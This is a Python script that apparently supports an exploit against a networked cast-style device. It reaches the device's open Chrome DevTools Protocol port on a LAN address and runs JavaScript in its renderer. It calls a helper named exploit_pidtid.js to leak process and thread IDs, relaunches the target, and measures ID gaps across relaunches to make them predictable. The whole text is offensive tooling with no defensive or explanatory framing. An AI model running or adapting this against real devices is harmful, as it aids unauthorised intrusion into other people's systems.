import subprocess, re, json, time, sys
IP='192.168.9.96'
def run(cmd, t=25):
    try: return subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=t).stdout
    except subprocess.TimeoutExpired: return ''
def cdp_alive(): return run("curl -s -m 2 http://%s:9222/json"%IP,3).strip().startswith('[')
def procs():
    out=run("timeout 15 node /tmp/getprocessinfo.mjs",16)
    try: return json.loads(out.strip().splitlines()[-1])
    except Exception: return None
def burst():
    return run('timeout 15 node /tmp/cdp_eval.mjs "(function(){var t=Date.now(),s=0;while(Date.now()-t<600){s+=Math.sqrt(s+1)}return s})()"',16)
def pidtid():
    for _ in range(30):
        out=run('timeout 12 node /tmp/cdp_eval.mjs "$(cat /tmp/exploit_pidtid.js)"',13)
        m=re.search(r'ret=(\d+)', out)
        if m: return int(m.group(1))
        time.sleep(0.5)
    return None
def relaunch():
    run('timeout 25 python3 /tmp/cast_relaunch.py >/dev/null 2>&1',26)
    for _ in range(25):
        time.sleep(1)
        if cdp_alive(): return True
    return False
def measure(tag=''):
    s1=procs(); 
    if not s1: return None
    burst()
    r=pidtid()
    s2=procs()
    ours=None
    for a in (s2 or []):
        o=[x for x in s1 if x['id']==a['id']]
        if a['type']=='renderer' and (not o or a['cpuTime']>o[0]['cpuTime']+0.02):
            ours=a['id']
    P=(r>>16) if r else None; T=(r&0xffff) if r else None
    return {'tag':tag,'P':P,'T':T,'G':ours,'gap':((P-ours)%4096) if (P and ours) else None,'renderers':[x['id'] for x in (s1 or []) if x['type']=='renderer']}
if __name__=='__main__':
    if not cdp_alive():
        if not relaunch(): print(json.dumps({'err':'no cdp'})); sys.exit(1)
    if sys.argv[1:2]==['relaunch']:
        g0=measure('before'); ok=relaunch(); time.sleep(2); g1=measure('after')
        print(json.dumps({'before':g0,'after':g1,'relaunch_ok':ok,'K':(((g0['gap']-g1['gap'])%4096) if g0 and g1 and g0['gap'] is not None and g1['gap'] is not None else None)}))
    else:
        print(json.dumps(measure('now')))
